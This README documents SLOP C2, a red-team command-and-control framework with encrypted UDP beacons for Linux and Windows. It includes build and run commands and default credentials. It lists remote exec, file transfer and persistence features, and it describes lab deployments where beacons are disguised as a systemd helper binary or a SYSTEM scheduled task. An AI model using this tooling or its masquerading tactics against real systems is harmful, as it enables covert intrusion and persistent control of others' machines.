# SLOP C2

**Multiplayer command & control written in [Blood](https://bloodlang.com) 0.0.28 — KCP over UDP, ChaCha20-Poly1305, Linux + Windows beacons, operator CLI, web UI, and a native GPU operator console.**

![Blood 0.0.28](https://img.shields.io/badge/Blood-0.0.28-ff4d4d)
![Linux + Windows](https://img.shields.io/badge/beacons-Linux%20%2B%20Windows-ff4d4d)
![Transport](https://img.shields.io/badge/transport-KCP%2FUDP-ff4d4d)
![License: Unlicense](https://img.shields.io/badge/license-Unlicense-ff4d4d)
[![X @syndrowm](https://img.shields.io/badge/X-@syndrowm-000000?logo=x&logoColor=white)](https://x.com/syndrowm)

[GitHub Pages](https://syndrowm.github.io/slopC2/) · [X / Twitter @syndrowm](https://x.com/syndrowm)

> **For authorized red-team engagements, CTFs, and isolated lab use only.** The default PSK and demo accounts are lab defaults; rebuild and rotate them before real use.

## Demo

[![Watch the SLOP C2 demo](media/poster.png)](media/demo.mp4)

- [`media/demo.mp4`](media/demo.mp4) — 21.6s, 1920×1080, H.264/AAC: opening disclaimer, spooky SLOP C2 logo, snap zooms onto live Windows beacons and results, Linux `exec`, and the pixel hacker mascot. Heavy-bass dubstep soundtrack, no voiceover.
- [`media/demo-twitter.mp4`](media/demo-twitter.mp4) — 20s, 1080×1080 social cut.
- [Landing page](https://syndrowm.github.io/slopC2/) — hosted on GitHub Pages ([source `index.html`](index.html)).
- [`media/poster.png`](media/poster.png), [`media/intro.png`](media/intro.png), [`media/outro.png`](media/outro.png) — poster and title cards.

## Features

- **Multi-operator teamserver** — authenticated operators share live beacon state, task queue, and event feed; every task records the operator who ran it.
- **KCP/UDP beacon protocol** — reliable ordered UDP with retransmit, fast resend, windowing, and fragmentation; encrypted per-session envelopes with random nonces.
- **Cross-platform beacons** — static stripped musl ELF for Linux and PE32+ for Windows. Same KCP/wire protocol; Windows branches for `cmd.exe`, `whoami`, `tasklist`, `ipconfig`/`netstat`, and HKCU Run persistence.
- **Native Blood UI** — GPU-rendered operator console built with `pkg/ui`: beacon sidebar, session actions, framed output, live events.
- **Web UI + API** — browser console served by the teamserver on `:8080` for remote operators over a tunnel.
- **Styled operator CLI** — colored tables, event icons, framed results, pretty prompt, plus machine-readable one-shot `--exec` mode.

## Components

| Path | Description |
|---|---|
| `src/server.blood` | Teamserver: KCP/UDP listener (`:4000`), TCP operator server (`:4001`), web UI/API (`:8080`). |
| `src/beacon.blood` | Beacon: static Linux musl ELF and Windows x86_64 PE builds. |
| `src/kcp.blood` | KCP-compatible reliable UDP transport. |
| `src/wire.blood` | ChaCha20-Poly1305 datagram envelopes. |
| `src/msg.blood` | Binary typed message protocol. |
| `src/operator.blood` | Interactive and one-shot operator CLI. |
| `src/web.blood` | HTTP server for the web UI and JSON API. |
| `web/index.html` | Browser UI served by the teamserver. |
| `native-ui/` | Native Blood `pkg/ui` desktop operator console source. |
| `scripts/build-windows.sh` | Windows cross-compile helper. |
| `ops.txt` | Operator accounts in `user:password` form (`admin:redteam`, `alpha:alphapass`, `bravo:bravopass`). |
| `media/` | Demo videos, poster/title cards, and bundled OFL fonts. |
| `marketing/` | Generator scripts and launch-post draft for the demo assets. |

Build outputs go to `bin/` (`server`, `beacon`, `beacon.exe`, `operator`, `c2ui`) and are not committed; build them with the commands below.

## Architecture

```text
                    UDP/4000 (KCP + ChaCha20-Poly1305)
  ┌──────────────────────────┐  ◀────────────────────────────  ┌──────────────────┐
  │  Teamserver              │                                  │  Beacon          │
  │  src/server.blood        │  ─────────────────────────────▶  │  Linux / Windows │
  │  tasks · events · auth   │        TASK / RESULT             │  static binary   │
  └──────┬─────────┬─────────┘                                  └──────────────────┘
         │         │
  TCP/4001│         │HTTP/8080
         ▼         ▼
  ┌────────────┐  ┌──────────────┐
  │ Operator   │  │ Web UI       │
  │ CLI        │  │ web/index.html│
  └────────────┘  └──────────────┘
         ▲
         │ HTTP/8080
  ┌────────────┐
  │ Native UI  │
  │ native-ui/ │
  └────────────┘
```

## Protocol

- **Transport:** KCP-compatible reliable ordered UDP (`src/kcp.blood`): 24-byte header (`conv, cmd, frg, wnd, ts, sn, una, len`), PUSH/ACK/WASK/WINS, sequence reassembly, RTO retransmit, fast resend, windowing.
- **Encryption:** each UDP datagram is `[u64 session_id LE][12-byte random nonce][ChaCha20-Poly1305 ciphertext+tag]`; key = `SHA256(psk || session_id LE)`, AAD = session id (`src/wire.blood`).
- **Messages:** binary typed protocol (`src/msg.blood`): HELLO/HELLO_ACK, POLL, TASK, RESULT, CONFIG, PING/PONG.
- **Ops:** `exec`, `ls`, `download`, `upload`, `sysinfo`, `ps`, `netstat`, `sleep`, `exit`, `persist`, `cat`, `env`.
- **Multi-player:** multiple authenticated operators share beacon/task state; events (checkin/offline/task/result) are broadcast live to all connected operators; tasks record the operator name.
- **Beacon behavior:** stable beacon ID (`SHA256(psk || hostname:machine-id)`), fresh random session ID per start, jittered poll (`--sleep` default 5000 ms, `--jitter` default 20%), resends HELLO until acked and every 30 s, static binary, defaults baked in so no secrets appear in `ps` when launched with no args.
- **Stealth notes:** encrypted UDP, no plaintext protocol strings on the wire, randomized session IDs and nonces, jittered polling, stripped static binary. The default PSK is compiled into the binary for lab convenience; rebuild with `--psk` for real engagements.

## Build

Requires `clang` 16+ and `musl-dev`/`musl-tools` for the static beacon. All commands run from the repository root.

```sh
export PATH=$HOME/.blood/bin:$PATH
blood test
blood build c2.server.main   -o bin/server   --release
blood build c2.operator.main -o bin/operator --release
blood build c2.beacon.main   -o bin/beacon   --release --target x86_64-unknown-linux-musl
# Windows cross-build (needs xwin MSVC/SDK libs + ~/.local/bin/win-clang wrapper)
scripts/build-windows.sh
```

## Run

```sh
# teamserver (web UI on :8080 by default; --web PORT to change)
./bin/server --udp 4000 --tcp 4001 --web 8080 --psk 'blood-c2-lab-psk-2026' --users ops.txt

# beacon (defaults: --server 10.77.0.3:4000 --psk blood-c2-lab-psk-2026 --sleep 5000 --jitter 20)
./bin/beacon

# web UI: open http://10.77.0.3:8080/ and log in with an ops.txt account

# operator (interactive)
./bin/operator --server 10.77.0.3:4001 --user alpha --pass alphapass
# one-shot (machine-readable)
./bin/operator --server 10.77.0.3:4001 --user alpha --pass alphapass --exec "list"
# one-shot with colors/framing
./bin/operator --server 10.77.0.3:4001 --user alpha --pass alphapass --pretty --exec "sysinfo <beacon_id>"
```

Operator commands: `list`, `events`, `tasks <beacon_id>`, `exec <id> <cmd...>`, `ls <id> [path]`, `clear`,
`cat <id> <path>`, `download <id> <remote> [local]`, `upload <id> <local> <remote>`,
`sysinfo|ps|netstat|env <id>`, `sleep <id> <ms> <jitter%>`, `persist <id>`, `exit-beacon <id>`,
`result <task_id>`, `wait <task_id>`, `raw <line>`, `quit`.

## Native UI build (Linux)

`pkg/ui` needs Clang 19+, `lld-19`, wgpu-native v29, Vulkan, and the Wayland/XCB/xkbcommon/FreeType/HarfBuzz/Fontconfig dev packages. On this host these are installed (`clang-19`, `lld-19`, `mesa-vulkan-drivers`, wgpu-native v29 in `/usr/local/{include,lib}`, wrapper `~/.local/bin/wgpu-clang`).

```sh
cd native-ui
BLOOD_CC=$HOME/.local/bin/wgpu-clang blood build c2ui.main -o ../bin/c2ui --release
DISPLAY=:0 ./../bin/c2ui --server 127.0.0.1:8080 --user alpha --pass alphapass
```

Verified headless under Xvfb (1280×800): login, beacon list, beacon selection, `sysinfo` and `exec` tasks rendered in the output console.

## Windows build

Cross-compiled from Linux with `x86_64-pc-windows-msvc`:

- Toolchain: `clang-19`, `lld-19` (Debian bookworm packages).
- MSVC CRT + Windows SDK import libs: fetched with `xwin` (`~/.local/xwin`, 631 MB): `kernel32.lib`, `synchronization.lib`, `bcrypt.lib`, `ws2_32.lib`, `legacy_stdio_definitions.lib`, `msvcrt.lib`, `ucrt.lib`, `vcruntime.lib`.
- Wrapper `~/.local/bin/win-clang`:

  ```sh
  #!/bin/sh
  XWIN="$HOME/.local/xwin"
  exec /usr/bin/clang-19 --target=x86_64-pc-windows-msvc -fuse-ld=lld \
    -Wl,/libpath:"$XWIN/crt/lib/x86_64" \
    -Wl,/libpath:"$XWIN/sdk/lib/um/x86_64" \
    -Wl,/libpath:"$XWIN/sdk/lib/ucrt/x86_64" "$@"
  ```

- Build: `scripts/build-windows.sh` → `bin/beacon.exe` (763 KB PE32+).
- Tested under Wine 8.0: check-in, `sysinfo`, `exec ver`, `ls`, `cat`, `env`, `sleep`, `upload`, `download`, `persist` (HKCU Run). `ps`/`netstat` call `tasklist` / `ipconfig`+`netstat`, which real Windows has.
- Deployed to lab Windows hosts: `10.100.100.5` (`SIRIUS$`, `OSCORP\nosborn`, scheduled task `SystemHealth` as SYSTEM) and `10.100.100.203` (`VEGA$`, same). `10.100.100.200` is domain-trust-broken and local `.\nosborn` has no admin share/WMI access; left alone.

## Lab deployment (authorized test range)

- Teamserver runs on `10.77.0.3` (this host): UDP 4000 / TCP 4001 / HTTP 8080.
- Linux beacons deployed as `/usr/lib/systemd/systemd-networkd-helper` (mode 755, no args) on `10.100.100.6`, `.12`, `.18`, `.24`, `.27`, `.36` (Linux x86_64).
- Windows beacons deployed on `10.100.100.5` (`sirius`) and `10.100.100.203` (`vega`) via scheduled task `SystemHealth`.
- `10.100.100.1` gateway was never touched.

## Media and marketing sources

`media/`:

- `demo.mp4` — 21.6s 1920×1080 H.264/AAC demo: opens with a 1.2s bold Halloween card — "FOR EDUCATIONAL PURPOSES ONLY" in dripping Nosifer font, blood-orange glow, bats, lightning flashes, screen-shake slam-in, and thunder/boom impact — then the spooky **SLOP C2** logo (Nosifer + Creepster), red theme, cursor-free capture, snap zooms onto the live Windows beacons (`sirius` 10.100.100.5, `vega` 10.100.100.203) and their `sysinfo`, Linux `exec`, results, and full UI; animated pixel-art red-hoodie hacker mascot (with laptop) hops across panels, sits on borders, and celebrates results; heavy-bass dubstep soundtrack (140 BPM half-time drums, wobble growl bass, sub, risers, two drops) + UI/whoosh SFX, no voiceover.
- `demo-twitter.mp4` — 20s 1080×1080 social cut, includes the opening disclaimer card, same audio, no captions.
- `poster.png`, `intro.png`, `outro.png` — video poster and title cards.
- `fonts/` — `Creepster-Regular.ttf` and `Nosifer-Regular.ttf` (SIL Open Font License).

`marketing/`:

- `make_dubstep.py` — synthesizes the heavy-bass dubstep soundtrack.
- `make_cards.py` — renders `media/intro.png` and `media/outro.png` with the spooky logo fonts.
- `make_sprite.py`, `sprite_anim.py` — pixel mascot poses and animation timing.
- `make_favicon.py` — renders the pixel mascot into `favicon.ico`, `favicon.png`, and `apple-touch-icon.png`.
- `make_disclaimer.py`, `disclaimer_card.py` — opening disclaimer animation and audio impact.
- `launch-post.md` — launch post draft.

## GitHub Pages

Live at **https://syndrowm.github.io/slopC2/**.

The repository root is the static site: `index.html` loads `media/demo.mp4`, `media/poster.png`, and `media/fonts/` via relative paths, with the pixel hacker mascot as `favicon.ico` / `favicon.png` / `apple-touch-icon.png`. `.nojekyll` is included so GitHub Pages serves the files as-is. Enable **Settings → Pages → Deploy from a branch → `main` / `/ (root)`**.

## Limitations

- Blood 0.0.28 has no FreeBSD target: FreeBSD hosts `.9`/`.21` are not supported by this beacon.
- Windows cross-compilation (`x86_64-pc-windows-msvc`) requires xwin MSVC/SDK libs; `.200` is not deployed (broken domain trust / no admin share).
- KCP `frg` is 8-bit, so single messages are capped at ~350 KB; `download` caps at 300 KB and `exec` output truncates at 250 KB.
- `std.crypto` is marked unaudited/pre-alpha by Blood; acceptable for lab use, evaluate before production.

## License

Released into the public domain under the [Unlicense](LICENSE). See [`LICENSE`](LICENSE).

SLOP C2 is provided for authorized security testing, red-team engagements, and isolated lab environments only. Do not use it against systems you do not own or have explicit written permission to test.
